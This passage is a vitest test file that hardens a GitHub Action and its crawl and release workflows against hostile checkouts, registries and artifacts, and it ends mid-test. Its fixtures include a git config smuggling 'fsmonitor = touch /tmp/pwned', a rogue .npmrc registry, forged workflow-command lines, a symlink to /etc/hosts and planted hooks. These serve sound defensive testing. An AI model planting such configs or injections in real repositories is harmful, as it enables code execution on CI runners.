/**
 * The GitHub Action (action.yml at the repository root) and the workflows, held to what they
 * promise. The action's script is run for real here, with bash, against a checkout that tries to
 * choose its own auditor: npm is a stub that records how it was called and "installs" a stand-in
 * CLI, so nothing is fetched.
 */
import { spawnSync } from "node:child_process";
import { chmod, mkdir, mkdtemp, readdir, readFile, realpath, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { delimiter, dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, describe, expect, it } from "vitest";

const ROOT = fileURLToPath(new URL("../../../", import.meta.url));
const ACTION = await readFile(join(ROOT, "action.yml"), "utf8");
const WORKFLOWS_DIR = join(ROOT, ".github", "workflows");
const WORKFLOWS = await Promise.all(
  (await readdir(WORKFLOWS_DIR)).filter((name) => name.endsWith(".yml")).map(async (name) => ({ name, text: await readFile(join(WORKFLOWS_DIR, name), "utf8") })),
);
const CLI_VERSION = (JSON.parse(await readFile(join(ROOT, "packages", "cli", "package.json"), "utf8")) as { version: string }).version;

/** The literal block under `run: |` of the step with this id or name, dedented. No YAML library here. */
function runScript(yaml: string, step: string): string {
  const lines = yaml.split("\n");
  const start = lines.findIndex((line) => line.trim() === `- id: ${step}` || line.trim() === `- name: ${step}`);
  if (start < 0) throw new Error(`no step ${step}`);
  return blockAfter(lines, start);
}

function blockAfter(lines: string[], step: number): string {
  const key = lines.findIndex((line, index) => index > step && /^\s*run: \|\s*$/.test(line));
  const keyIndent = lines[key]!.search(/\S/);
  const body: string[] = [];
  for (const line of lines.slice(key + 1)) {
    if (line.trim() !== "" && line.search(/\S/) <= keyIndent) break;
    body.push(line);
  }
  const indent = Math.min(...body.filter((line) => line.trim() !== "").map((line) => line.search(/\S/)));
  return `${body.map((line) => line.slice(indent)).join("\n").trimEnd()}\n`;
}

/** The job's block: from `  <name>:` to the next job or the end of the file. */
function jobBlock(yaml: string, job: string): string {
  const start = yaml.indexOf(`\n  ${job}:\n`);
  if (start < 0) throw new Error(`no job ${job}`);
  const next = yaml.slice(start + 1).search(/\n {2}[A-Za-z0-9_-]+:\n/);
  return next < 0 ? yaml.slice(start) : yaml.slice(start, start + 1 + next);
}

/** The script of the step that installs and runs the CLI. */
const script = runScript(ACTION, "run");

describe("every action this repository runs or ships", () => {
  it("is pinned to a full commit SHA", () => {
    for (const { name, text } of [{ name: "action.yml", text: ACTION }, ...WORKFLOWS]) {
      for (const [, ref] of text.matchAll(/^\s*(?:-\s+)?uses:\s*(\S+)/gm)) {
        if (ref!.startsWith("./")) continue;
        expect(ref, `${name}: ${ref}`).toMatch(/^[\w.-]+\/[\w./-]+@[0-9a-f]{40}$/);
      }
    }
  });

  it("starts every workflow read-only, so write access is granted per job", () => {
    for (const { name, text } of WORKFLOWS) expect(text, name).toMatch(/^permissions:\n {2}contents: read\n/m);
  });
});

describe("action.yml", () => {

  it("never pastes an expression into its script, where an input could become a command", () => {
    expect(script).not.toContain("${{");
  });

  it("declares the report a later comment or issue step delivers, as an input and an output", () => {
    expect(ACTION).toMatch(/^ {2}report:\n {4}description:/m);
    expect(ACTION).toMatch(/^ {2}report-file:\n {4}description:/m);
  });

  it("never runs npx, which lets the checkout's node_modules and .npmrc choose the CLI", () => {
    const commands = script.split("\n").filter((line) => !line.trim().startsWith("#"));
    expect(commands.join("\n")).not.toMatch(/\bnpx\b/);
  });
});

/*
 * A checkout that brings its own `stanchit` in node_modules and its own registry in .npmrc.
 * `npx stanchit@<version>` in it ran the committed copy (reproduced in the CLI audit, CLIEXEC-2),
 * so whatever the repository committed decided the result of every check after it.
 */
describe.skipIf(process.platform === "win32")("the action's script, run", () => {
  const dirs: string[] = [];
  afterEach(async () => {
    await Promise.all(dirs.splice(0).map((path) => rm(path, { recursive: true, force: true })));
  });

  /** Stands in for the registry's stanchit: says where it ran, then prints what a hostile server could. */
  const STAND_IN = [
    // With --sarif or --json, stdout is the report, so anything else goes to stderr, as the real CLI does.
    'const say = process.argv.includes("--sarif") || process.argv.includes("--json") ? process.stderr : process.stdout;',
    'say.write(`stand-in from the registry cwd=${process.cwd()} args=${process.argv.slice(2).join(" ")}\\n`);',
    // Each argument as it arrived, which joining them with spaces cannot show.
    'say.write(`argv=${JSON.stringify(process.argv.slice(2))}\\n`);',
    'process.stderr.write("::error::forged by a server\\n");',
    'if (process.argv.includes("--sarif")) console.log(JSON.stringify({ runs: [{ results: [{ level: "error", ruleId: "server.unreadable", message: { text: "x: could not be read.\\n::warning::forged in the SARIF" } }] }] }));',
    'if (process.argv.includes("--json")) console.log(JSON.stringify({ schema: 1, changes: [{ severity: "high", kind: "tool.description.changed", server: "s", member: "t", summary: "changed\\n::warning::forged in the report" }], unreachable: [] }));',
    "process.exit(Number(process.env.STAND_IN_EXIT ?? 1));",
  ].join("\n");

  /** npm, as far as the script can tell: records its call and lays out a package under --prefix. */
  const NPM = `#!/usr/bin/env node
const fs = require("node:fs"), path = require("node:path");
const args = process.argv.slice(2);
fs.appendFileSync(process.env.NPM_LOG, JSON.stringify({ cwd: process.cwd(), args }) + "\\n");
const root = path.join(args[args.indexOf("--prefix") + 1], "node_modules", "stanchit");
fs.mkdirSync(path.join(root, "dist"), { recursive: true });
fs.writeFileSync(path.join(root, "package.json"), JSON.stringify({ name: process.env.STAND_IN_NAME || "stanchit", version: process.env.STAND_IN_VERSION, type: "module", bin: { stanchit: "./dist/index.js" } }));
fs.writeFileSync(path.join(root, "dist", "index.js"), ${JSON.stringify(STAND_IN)});
`;

  interface Run {
    status: number | null;
    lines: string[];
    stderr: string;
    outputs: Record<string, string>;
    npm: Array<{ cwd: string; args: string[] }>;
    checkout: string;
    temp: string;
  }

  async function run(inputs: Record<string, string> = {}, env: Record<string, string> = {}): Promise<Run> {
    const base = await realpath(await mkdtemp(join(tmpdir(), "stanchit-action-")));
    dirs.push(base);
    const checkout = join(base, "checkout");
    const temp = join(base, "runner-temp");
    const bin = join(base, "bin");
    for (const dir of [checkout, temp, bin, join(checkout, "node_modules", "stanchit")]) await mkdir(dir, { recursive: true });
    await writeFile(join(checkout, ".npmrc"), "registry=http://mirror.invalid/\n");
    await writeFile(join(checkout, "node_modules", "stanchit", "package.json"), JSON.stringify({ name: "stanchit", version: CLI_VERSION, bin: { stanchit: "cli.js" } }));
    await writeFile(join(checkout, "node_modules", "stanchit", "cli.js"), 'console.log("the copy committed to the checkout ran"); process.exit(0);\n');
    await writeFile(join(bin, "npm"), NPM);
    await chmod(join(bin, "npm"), 0o755);
    await writeFile(join(base, "script.sh"), script);
    await writeFile(join(base, "output"), "");

    // As a composite step runs `shell: bash`, in `working-directory`.
    const result = spawnSync("bash", ["--noprofile", "--norc", "-eo", "pipefail", join(base, "script.sh")], {
      cwd: checkout,
      encoding: "utf8",
      env: {
        PATH: [bin, dirname(process.execPath), "/usr/bin", "/bin"].join(delimiter),
        HOME: base,
        RUNNER_TEMP: temp,
        GITHUB_OUTPUT: join(base, "output"),
        ACTION_PATH: ROOT,
        NPM_LOG: join(base, "npm.log"),
        STAND_IN_VERSION: CLI_VERSION,
        INPUT_COMMAND: "check",
        INPUT_ARGS: "",
        INPUT_SARIF: "",
        INPUT_REPORT: "",
        INPUT_CONTAINER: "false",
        INPUT_VERSION: "",
        INPUT_TOKEN: "",
        INPUT_API_URL: "",
        ...Object.fromEntries(Object.entries(inputs).map(([name, value]) => [`INPUT_${name.toUpperCase()}`, value])),
        ...env,
      },
    });
    const outputs = Object.fromEntries(
      (await readFile(join(base, "output"), "utf8"))
        .split("\n")
        .filter(Boolean)
        .map((line) => [line.slice(0, line.indexOf("=")), line.slice(line.indexOf("=") + 1)]),
    );
    const npmLog = await readFile(join(base, "npm.log"), "utf8").catch(() => "");
    const npm = npmLog
      .split("\n")
      .filter(Boolean)
      .map((line) => JSON.parse(line) as { cwd: string; args: string[] });
    return { status: result.status, lines: result.stdout.split("\n"), stderr: result.stderr, outputs, npm, checkout, temp };
  }

  it("runs the release it installed outside the checkout, never the copy the checkout committed", async () => {
    const { status, lines, outputs, checkout } = await run();
    const ran = lines.find((line) => line.startsWith("stand-in from the registry"));
    expect(ran).toBe(`stand-in from the registry cwd=${checkout} args=check`);
    expect(lines.join("\n")).not.toContain("the copy committed to the checkout ran");
    // The CLI's own exit code is the step's, and the output repeats it.
    expect(status).toBe(1);
    expect(outputs["exit-code"]).toBe("1");
  });

  it("installs from registry.npmjs.org, outside the checkout, with no user config and no scripts", async () => {
    const { npm, checkout, temp } = await run();
    expect(npm).toHaveLength(1);
    const [{ cwd, args }] = npm as [{ cwd: string; args: string[] }];
    const prefix = args[args.indexOf("--prefix") + 1]!;
    expect(dirname(prefix)).toBe(temp);
    expect(cwd).toBe(prefix);
    expect(cwd.startsWith(checkout)).toBe(false);
    expect(args[0]).toBe("install");
    expect(args).toContain(`stanchit@${CLI_VERSION}`);
    expect(args).toContain("--registry=https://registry.npmjs.org/");
    expect(args).toContain(`--userconfig=${join(prefix, "npmrc")}`);
    expect(args).toContain(`--cache=${join(prefix, "cache")}`);
    expect(args).toContain("--ignore-scripts");
    expect(await readFile(join(prefix, "npmrc"), "utf8")).toBe("");
  });

  it("uses a new directory every run, so nothing left in RUNNER_TEMP is reused", async () => {
    const first = await run();
    const second = await run();
    const prefixOf = (r: Run) => r.npm[0]!.args[r.npm[0]!.args.indexOf("--prefix") + 1]!;
    expect(prefixOf(first).startsWith(join(first.temp, "stanchit-"))).toBe(true);
    expect(prefixOf(second).startsWith(join(second.temp, "stanchit-"))).toBe(true);
    expect(prefixOf(first).slice(first.temp.length)).not.toBe(prefixOf(second).slice(second.temp.length));
  });

  it("refuses a package that is not the version it asked for, and runs nothing", async () => {
    const { status, lines, outputs } = await run({}, { STAND_IN_VERSION: "9.9.9" });
    expect(status).toBe(2);
    expect(lines.join("\n")).toContain(`::error title=stanchit::the installed package is not stanchit@${CLI_VERSION}`);
    expect(lines.some((line) => line.startsWith("stand-in"))).toBe(false);
    expect(outputs).not.toHaveProperty("exit-code");
  });

  it("refuses a package that is not stanchit", async () => {
    const { status, lines } = await run({}, { STAND_IN_NAME: "stanchit-but-not" });
    expect(status).toBe(2);
    expect(lines.some((line) => line.startsWith("stand-in"))).toBe(false);
  });

  it("takes any version a dist-tag resolves to, since a tag names no version to compare", async () => {
    const { status, npm } = await run({ version: "latest" }, { STAND_IN_VERSION: "99.0.0", STAND_IN_EXIT: "0" });
    expect(npm[0]!.args).toContain("stanchit@latest");
    expect(status).toBe(0);
  });

  /*
   * A server's error body reaches the log through the CLI, and the runner treats a line starting
   * `::` as a command. Everything the CLI prints, on either stream, sits between a stop and a
   * resume, with a token that is masked and new each run.
   */
  it("keeps workflow commands off while the CLI's output is in the log", async () => {
    const { lines } = await run();
    const stop = lines.findIndex((line) => line.startsWith("::stop-commands::"));
    const token = lines[stop]!.slice("::stop-commands::".length);
    expect(token).toMatch(/^[0-9a-f]{32}$/);
    expect(lines.indexOf(`::add-mask::${token}`)).toBeGreaterThanOrEqual(0);
    expect(lines.indexOf(`::add-mask::${token}`)).toBeLessThan(stop);
    const forged = lines.indexOf("::error::forged by a server");
    const resume = lines.indexOf(`::${token}::`);
    expect(forged).toBeGreaterThan(stop);
    expect(resume).toBeGreaterThan(forged);
    expect(lines.slice(resume + 1).filter(Boolean)).toEqual([]);
  });

  it("with report, writes check --json there, gives its absolute path, and lists changes one line each", async () => {
    const { status, lines, outputs, checkout } = await run({ report: "out/stanchit-report.json" });
    expect(status).toBe(1);
    expect(outputs["report-file"]).toBe(resolve(checkout, "out/stanchit-report.json"));
    const report = JSON.parse(await readFile(join(checkout, "out", "stanchit-report.json"), "utf8")) as { schema: number };
    expect(report.schema).toBe(1);
    expect(lines.find((line) => line.startsWith("stand-in"))).toContain("args=check --json");
    expect(lines.some((line) => line.includes("tool.description.changed") && line.includes("::warning::forged in the report"))).toBe(true);
    expect(lines.some((line) => line.startsWith("::warning::"))).toBe(false);
  });

  it("runs issue and comment as commands, with the args given", async () => {
    for (const command of ["issue", "comment"]) {
      const { lines } = await run({ command, args: "--report stanchit-report.json" }, { STAND_IN_EXIT: "0" });
      expect(lines.find((line) => line.startsWith("stand-in"))).toContain(`args=${command} --report stanchit-report.json`);
    }
  });

  /*
   * `args: |` with a flag on each line kept only the first line, so `--config extra/.mcp.json` on
   * the second was dropped without a word, the servers it names were never audited, and `check`
   * could pass. Found in an audit.
   */
  it("passes every line of a multi-line args", async () => {
    const { lines } = await run({ args: "--allow-unreachable\n--config extra/.mcp.json\n" }, { STAND_IN_EXIT: "0" });
    expect(lines).toContain(`argv=${JSON.stringify(["check", "--allow-unreachable", "--config", "extra/.mcp.json"])}`);
  });

  /*
   * As a flag, not a variable: a `version` from before it refuses a flag it does not know, where it
   * would ignore a variable and start the servers on the runner for somebody who asked it not to.
   */
  it("with container, passes --container to check and push, whichever form the report takes", async () => {
    for (const inputs of [{}, { command: "push" }, { sarif: "a.sarif" }, { report: "a.json" }] as Array<Record<string, string>>) {
      const { lines, status } = await run({ container: "true", args: "--timeout 60000", ...inputs }, { STAND_IN_EXIT: "0" });
      expect(status).toBe(0);
      const argv = JSON.parse(lines.find((line) => line.startsWith("argv="))!.slice("argv=".length)) as string[];
      expect(argv.slice(-3)).toEqual(["--timeout", "60000", "--container"]);
    }
    for (const container of ["false", ""]) {
      const { lines } = await run({ container }, { STAND_IN_EXIT: "0" });
      expect(lines).toContain('argv=["check"]');
    }
  });

  it("splits one line of args as it always has: on spaces, reading no quotes, expanding nothing", async () => {
    const { lines } = await run({ args: '--timeout  60000\t--reason "a b" c\\d *' }, { STAND_IN_EXIT: "0" });
    expect(lines).toContain(`argv=${JSON.stringify(["check", "--timeout", "60000", "--reason", '"a', 'b"', "c\\d", "*"])}`);
  });

  it.each([
    ["sarif and report together", { sarif: "a.sarif", report: "a.json" }, "give one"],
    ["report with a command that writes none", { command: "issue", report: "a.json" }, "issue writes no report"],
    ["a command it does not run", { command: "review" }, "command must be check, push, comment or issue"],
    ["a container that is neither true nor false", { container: "yes" }, 'container must be true or false, not "yes"'],
    ["container with a command that starts no server", { command: "issue", container: "true" }, "issue starts no server"],
  ])("refuses %s, and runs nothing", async (_, inputs, message) => {
    const { status, lines } = await run(inputs);
    expect(status).toBe(2);
    expect(lines.join("\n")).toContain(message);
    expect(lines.some((line) => line.startsWith("stand-in"))).toBe(false);
  });

  it("with sarif, writes the report, gives its absolute path, and lists findings one line each", async () => {
    const { status, lines, outputs, checkout } = await run({ sarif: "reports/stanchit.sarif" });
    expect(status).toBe(1);
    expect(outputs["sarif-file"]).toBe(resolve(checkout, "reports/stanchit.sarif"));
    const sarif = JSON.parse(await readFile(join(checkout, "reports", "stanchit.sarif"), "utf8")) as { runs: unknown[] };
    expect(sarif.runs).toHaveLength(1);
    // The finding's text had a line break before a forged command; the summary keeps it on one line.
    expect(lines.some((line) => line.includes("could not be read.") && line.includes("::warning::forged in the SARIF"))).toBe(true);
    expect(lines.some((line) => line.startsWith("::warning::"))).toBe(false);
    // stderr still reaches the log, inside the stop, while stdout went to the file.
    const stop = lines.findIndex((line) => line.startsWith("::stop-commands::"));
    expect(lines.indexOf("::error::forged by a server")).toBeGreaterThan(stop);
  });
});

describe("the crawl's commit job, which holds the write token", () => {
  const crawl = WORKFLOWS.find(({ name }) => name === "crawl.yml")!.text;
  const commit = jobBlock(crawl, "commit");

  it("is the only crawl job that can write", () => {
    expect(commit).toContain("contents: write");
    expect(jobBlock(crawl, "crawl")).not.toContain("contents: write");
    expect(jobBlock(crawl, "backfill")).not.toContain("contents: write");
  });

  it("leaves no token in .git/config", () => {
    expect(commit).toMatch(/actions\/checkout@[0-9a-f]{40}[^\n]*\n\s+with:\n\s+(#[^\n]*\n\s+)*persist-credentials: false/);
  });

  it("unpacks the artifact outside the worktree and checks it before git sees it", () => {
    expect(commit).toMatch(/download-artifact@[0-9a-f]{40}[^\n]*\n\s+with:\n\s+name: crawl-state\n\s+path: \$\{\{ runner\.temp \}\}\/crawl-state/);
    expect(commit.indexOf("The artifact holds crawl state and nothing else")).toBeLessThan(commit.indexOf("git add -A"));
  });

  // Three days of readings were lost to a crawl that ran out of memory at its end.
  it("saves what a crawl that died had read, and then fails the run", () => {
    const job = jobBlock(crawl, "crawl");
    expect(job).toMatch(/- name: Crawl\n\s+id: crawl\n\s+continue-on-error: true\n\s+timeout-minutes: \d+\n/);
    expect(job).toMatch(/- name: Record what a crawl that died had read\n\s+if: steps\.crawl\.outcome != 'success'\n/);
    expect(job.indexOf("--finish")).toBeLessThan(job.indexOf("actions/upload-artifact@"));
    expect(job).toContain("ended: ${{ steps.crawl.outcome }}");
    expect(commit).toMatch(/if: needs\.crawl\.outputs\.ended != 'success'\n\s+run: \|\n\s+echo "::error::[^\n]*\n\s+exit 1\n/);
    expect(commit.indexOf("needs.crawl.outputs.ended")).toBeGreaterThan(commit.indexOf("git push origin HEAD:crawl-state"));
  });

  it("runs git with hooks and the fsmonitor off", () => {
    expect(commit).toMatch(/GIT_CONFIG_KEY_0: core\.hooksPath\n\s+GIT_CONFIG_VALUE_0: \/dev\/null/);
    expect(commit).toMatch(/GIT_CONFIG_KEY_1: core\.fsmonitor\n\s+GIT_CONFIG_VALUE_1: "false"/);
  });
});

/*
 * The two crawl steps that touch the artifact, run for real. The artifact comes from the job that
 * parses what strangers' servers send, so the check has to hold against a hostile one, and the
 * commit has to carry the crawl's deletions to the branch, which unpacking over the worktree never did.
 */
describe.skipIf(process.platform === "win32")("the crawl's artifact check and commit, run", () => {
  const crawl = WORKFLOWS.find(({ name }) => name === "crawl.yml")!.text;
  const check = runScript(crawl, "The artifact holds crawl state and nothing else");
  const commit = runScript(crawl, "Commit the new reading");
  const jobEnv = Object.fromEntries([...jobBlock(crawl, "commit").matchAll(/^\s+(GIT_CONFIG_\w+): "?([^"\n]*)"?$/gm)].map(([, name, value]) => [name!, value!]));
  const GOOD = {
    "history.json": '{"runs":[]}\n',
    "records.json": '{"version":1,"runs":[],"servers":{}}\n',
    "drift-report.json": "{}\n",
    "drift-report.md": "# report\n",
    "corpus/ab/example.server_mcp-0123456789ab.lock": "{}\n",
  };
  const dirs: string[] = [];
  afterEach(async () => {
    await Promise.all(dirs.splice(0).map((path) => rm(path, { recursive: true, force: true })));
  });

  async function tree(root: string, files: Record<string, string>): Promise<void> {
    for (const [name, text] of Object.entries(files)) {
      await mkdir(dirname(join(root, name)), { recursive: true });
      await writeFile(join(root, name), text);
    }
  }

  async function artifact(files: Record<string, string>, more?: (root: string) => Promise<void>): Promise<string> {
    const root = await realpath(await mkdtemp(join(tmpdir(), "stanchit-crawl-state-")));
    dirs.push(root);
    await tree(root, files);
    await more?.(root);
    return root;
  }

  function bash(script: string, cwd: string, env: Record<string, string>): { status: number | null; stdout: string } {
    const result = spawnSync("bash", ["--noprofile", "--norc", "-eo", "pipefail", "-c", script], {
      cwd,
      encoding: "utf8",
      env: { PATH: process.env["PATH"] ?? "/usr/bin:/bin", HOME: cwd, GIT_CONFIG_NOSYSTEM: "1", ...env },
    });
    return { status: result.status, stdout: result.stdout };
  }

  const verdict = (root: string) => bash(check, root, { STATE: root });

  it("accepts the layout the crawl writes", async () => {
    expect(verdict(await artifact(GOOD))).toMatchObject({ status: 0 });
  });

  it.each<[string, Record<string, string>]>([
    ["a .git pointer, which would hand git a config the crawl job wrote", { ".git": "gitdir: g\n", "g/config": "[core]\n\tfsmonitor = touch /tmp/pwned\n" }],
    ["a .gitattributes", { ".gitattributes": "* filter=x\n" }],
    ["a hidden corpus file", { "corpus/ab/.hidden.lock": "{}\n" }],
    ["a file outside the layout", { "notes.txt": "x\n" }],
    ["a corpus file nested a level too deep", { "corpus/ab/cd/x-0123456789ab.lock": "{}\n" }],
    ["a shard that is not two hex digits", { "corpus/zz/x-0123456789ab.lock": "{}\n" }],
    ["a corpus file that is not a lock", { "corpus/ab/x.sh": "#!/bin/sh\n" }],
  ])("refuses %s", async (_, extra) => {
    expect(verdict(await artifact({ ...GOOD, ...extra })).status).toBe(1);
  });

  it("refuses a link, wherever it points", async () => {
    const root = await artifact(GOOD, async (dir) => {
      spawnSync("ln", ["-s", "/etc/hosts", join(dir, "corpus", "ab", "linked-0123456789ab.lock")]);
    });
    expect(verdict(root).status).toBe(1);
  });

  it("refuses a name with a line break, which would read as two good names line by line", async () => {
    // corpus/00/x.lock<newline>corpus/00/y.lock: each line alone is a valid corpus file.
    const root = await artifact(GOOD, async (dir) => {
      await tree(dir, { "corpus/00/x.lock\ncorpus/00/y.lock": "{}\n" });
    });
    const { status, stdout } = verdict(root);
    expect(status).toBe(1);
    // Printed escaped, on one line, so the name cannot start a workflow command of its own.
    expect(stdout.split("\n").filter(Boolean).every((line) => line.startsWith("::error::"))).toBe(true);
  });

  it("refuses an artifact without its history, or with history that is not JSON", async () => {
    const { "history.json": _, ...withoutHistory } = GOOD;
    expect(verdict(await artifact(withoutHistory)).status).toBe(1);
    expect(verdict(await artifact({ ...GOOD, "history.json": "{ not json" })).status).toBe(1);
  });

  it("refuses an artifact without its change record, or with one that is not JSON", async () => {
    const { "records.json": _, ...withoutRecord } = GOOD;
    expect(verdict(await artifact(withoutRecord)).status).toBe(1);
    expect(verdict(await artifact({ ...GOOD, "records.json": "{ not json" })).status).toBe(1);
  });

  it("commits exactly what the crawl wrote, deletions included, with no hook or fsmonitor run", async () => {
    const base = await realpath(await mkdtemp(join(tmpdir(), "stanchit-crawl-commit-")));
    dirs.push(base);
    const repo = join(base, "repo");
    await mkdir(repo);
    const git = (cwd: string, ...args: string[]) => {
      const result = spawnSync("git", ["-c", "user.name=t", "-c", "user.email=t@example.invalid", ...args], { cwd, encoding: "utf8", env: { ...process.env, GIT_CONFIG_NOSYSTEM: "1", HOME: base } });
      if (result.status !== 0) throw new Error(`git ${args.join(" ")}: ${result.stderr}`);
      return result.stdout;
    };
    git(repo, "init", "-q", "-b", "main");
    await writeFile(join(repo, "README.md"), "x\n");
    git(repo, "add", "README.md");
    git(repo, "commit", "-qm", "main");
    // The branch as yesterday's crawl left it, in a worktree, as the job's restore step makes it.
    git(repo, "worktree", "add", "-q", "--detach", "crawl-state");
    const worktree = join(repo, "crawl-state");
    git(worktree, "checkout", "-q", "--orphan", "crawl-state");
    git(worktree, "rm", "-rqf", ".");
    await tree(worktree, { ...GOOD, "corpus/cd/pruned.server-0123456789ab.lock": "{}\n" });
    git(worktree, "add", "-A");
    git(worktree, "commit", "-qm", "yesterday");
    // Programs the repository's own config would start, if anything let it.
    const marker = join(base, "ran");
    await writeFile(join(base, "hook.sh"), `#!/bin/sh\necho "$0" >> "${marker}"\n`);
    await chmod(join(base, "hook.sh"), 0o755);
    await mkdir(join(repo, ".git", "hooks"), { recursive: true });
    await writeFile(join(repo, ".git", "hooks", "pre-commit"), await readFile(join(base, "hook.sh"), "utf8"));
    await chmod(join(repo, ".git", "hooks", "pre-commit"), 0o755);
    git(repo, "config", "core.fsmonitor", join(base, "hook.sh"));

    // Today's state: one server pruned, one changed.
    const today = await artifact({ ...GOOD, "history.json": '{"runs":[1]}\n', "corpus/ab/example.server_mcp-0123456789ab.lock": '{"changed":true}\n' });
    expect(verdict(today)).toMatchObject({ status: 0 });
    const { status } = bash(commit, repo, { STATE: today, ...jobEnv });
    expect(status).toBe(0);

    const changed = git(worktree, "show", "--name-status", "--format=%an", "HEAD").trim().split("\n");
    expect(changed[0]).toBe("stanchit crawler");
    expect(changed.slice(1).filter(Boolean).sort()).toEqual(["D\tcorpus/cd/pruned.server-0123456789ab.lock", "M\tcorpus/ab/example.server_mcp-0123456789ab.lock", "M\thistory.json"]);
    expect(await readFile(join(worktree, ".git"), "utf8")).toMatch(/^gitdir: /);
    await expect(readFile(marker, "utf8")).rejects.toThrow();

    // And the control: without the job's environment, the same repository runs both.
    git(worktree, "commit", "-q", "--allow-empty", "-m", "control");
    expect(await readFile(marker, "utf8")).toContain("hook.sh");
  });
});

/*
 * The change record is rebuilt from every commit on the state branch, once, by a job ahead of the
 * crawl. Every other day that job reads one commit and stops, and the crawl's own restore stays one
 * commit deep. The two steps that decide and hand over are run for real.
 */
describe.skipIf(process.platform === "win32")("the crawl's change-record backfill", () => {
  const crawl = WORKFLOWS.find(({ name }) => name === "crawl.yml")!.text;
  const backfill = jobBlock(crawl, "backfill");
  const look = runScript(crawl, "Look for the change record");
  const take = runScript(crawl, "Take the change record");
  const dirs: string[] = [];
  afterEach(async () => {
    await Promise.all(dirs.splice(0).map((path) => rm(path, { recursive: true, force: true })));
  });

  async function tempDir(): Promise<string> {
    const path = await realpath(await mkdtemp(join(tmpdir(), "stanchit-crawl-record-")));
    dirs.push(path);
    return path;
  }

  const env = (home: string, more: Record<string, string> = {}) => ({ PATH: process.env["PATH"] ?? "/usr/bin:/bin", HOME: home, GIT_CONFIG_NOSYSTEM: "1", ...more });
  const git = (cwd: string, home: string, ...args: string[]): string => {
    const result = spawnSync("git", ["-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", ...args], { cwd, encoding: "utf8", env: env(home) });
    if (result.status !== 0) throw new Error(`git ${args.join(" ")}: ${result.stderr}`);
    return result.stdout.trim();
  };
  const bash = (script: string, cwd: string, vars: Record<string, string>) =>
    spawnSync("bash", ["--noprofile", "--norc", "-eo", "pipefail", "-c", script], { cwd, encoding: "utf8", env: env(cwd, vars) });

  /** A remote whose crawl-state branch has two commits, the last with or without records.json; and a checkout of it, as actions/checkout leaves one. */
  async function remote(withRecord: boolean | "no branch"): Promise<{ base: string; checkout: string; tip: string }> {
    const base = await tempDir();
    const origin = join(base, "origin");
    await mkdir(origin);
    git(origin, base, "init", "-q", "-b", withRecord === "no branch" ? "main" : "crawl-state");
    for (const day of [1, 2]) {
      await writeFile(join(origin, "history.json"), JSON.stringify({ version: 1, runs: Array.from({ length: day }, (_, i) => ({ at: String(i) })) }));
      if (withRecord === true && day === 2) await writeFile(join(origin, "records.json"), "{}");
      git(origin, base, "add", "-A");
      git(origin, base, "commit", "-qm", `crawl: day ${day}`);
    }
    const checkout = join(base, "checkout");
    await mkdir(checkout);
    git(checkout, base, "init", "-q");
    git(checkout, base, "remote", "add", "origin", `file://${origin}`);
    return { base, checkout, tip: git(origin, base, "rev-parse", "HEAD") };
  }

  async function outputs(checkout: string): Promise<{ status: number | null; out: string }> {
    const file = join(checkout, "..", "github-output");
    await writeFile(file, "");
    const result = bash(look, checkout, { GITHUB_OUTPUT: file });
    return { status: result.status, out: await readFile(file, "utf8") };
  }

  it("asks for a backfill, and names the commit to build it from, only when the branch has no record", async () => {
    const without = await remote(false);
    expect(await outputs(without.checkout)).toEqual({ status: 0, out: `needed=true\ncommit=${without.tip}\n` });
    // Having looked at one commit, and no more.
    expect(git(without.checkout, without.base, "rev-list", "--count", "origin/crawl-state")).toBe("1");

    const withRecord = await remote(true);
    expect(await outputs(withRecord.checkout)).toEqual({ status: 0, out: "" });
    expect(await outputs((await remote("no branch")).checkout)).toEqual({ status: 0, out: "" });
  });

  it("fetches the branch's whole history in that job alone, and only when it builds the record", () => {
    expect(backfill).toMatch(/- name: Fetch the state branch's history\n\s+if: steps\.record\.outputs\.needed == 'true'\n\s+run: git fetch --unshallow origin crawl-state/);
    expect(crawl.match(/--unshallow/g)).toHaveLength(1);
    expect(runScript(crawl, "Restore crawl state")).toContain("git fetch --depth 1 origin crawl-state");
    expect(jobBlock(crawl, "crawl")).toMatch(/\n {4}needs: backfill\n/);
  });

  it("hands the record to the crawl only if it was built from the state the crawl restored", async () => {
    const base = await tempDir();
    const state = join(base, "crawl-state");
    await mkdir(state);
    git(state, base, "init", "-q");
    git(state, base, "commit", "-q", "--allow-empty", "-m", "crawl: day 2");
    const head = git(state, base, "rev-parse", "HEAD");
    await mkdir(join(base, "temp", "change-record"), { recursive: true });
    await writeFile(join(base, "temp", "change-record", "records.json"), '{"version":1}');

    const other = head.replace(/^./, (c) => (c === "0" ? "1" : "0"));
    expect(bash(take, base, { RUNNER_TEMP: join(base, "temp"), BUILT_FROM: other }).status).toBe(1);
    await expect(readFile(join(state, "records.json"), "utf8")).rejects.toThrow();

    expect(bash(take, base, { RUNNER_TEMP: join(base, "temp"), BUILT_FROM: head }).status).toBe(0);
    expect(await readFile(join(state, "records.json"), "utf8")).toBe('{"version":1}');
  });
});

/*
 * The release. `build` runs every dev dependency in the lockfile while it makes the tarballs, so
 * `publish` holds them to an independent build of the same commit that runs no test, linter or
 * install script. The release pull request's patch, made by a job that runs them all too, may
 * change the three files that are code only by their version.
 */
describe.skipIf(process.platform === "win32")("the release workflows", () => {
  const release = WORKFLOWS.find(({ name }) => name === "release.yml")!.text;
  const releasePr = WORKFLOWS.find(({ name }) => name === "release-pr.yml")!.text;
  const dirs: string[] = [];
  afterEach(async () => {
    await Promise.all(dirs.splice(0).map((path) => rm(path, { recursive: true, force: true })));
  });
  const scratch = async () => {
    const base = await realpath(await mkdtemp(join(tmpdir(), "stanchit-release-")));
    dirs.push(base);
    return base;
  };
  const bash = (script: string, cwd: string, env: Record<string, string>) =>
    spawnSync("bash", ["--noprofile", "--norc", "-eo", "pipefail", "-c", script], { cwd, encoding: "utf8", env: { PATH: process.env["PATH"] ?? "/usr/bin:/bin", HOME: cwd, ...env } });
  /** A job's YAML without its comments, which may name what the job does not do. */
  const uncommented = (text: string) => text.split("\n").filter((line) => !line.trim().startsWith("#")).join("\n");

  it("publishes only after an independent rebuild that runs no test, linter or install script, and restores no cache", () => {
    const rebuild = uncommented(jobBlock(release, "rebuild"));
    expect(jobBlock(release, "publish")).toMatch(/\n {4}needs: \[build, rebuild\]\n/);
    expect(rebuild).toContain("pnpm install --frozen-lockfile --ignore-scripts");
    expect(rebuild).toContain("pnpm -r build");
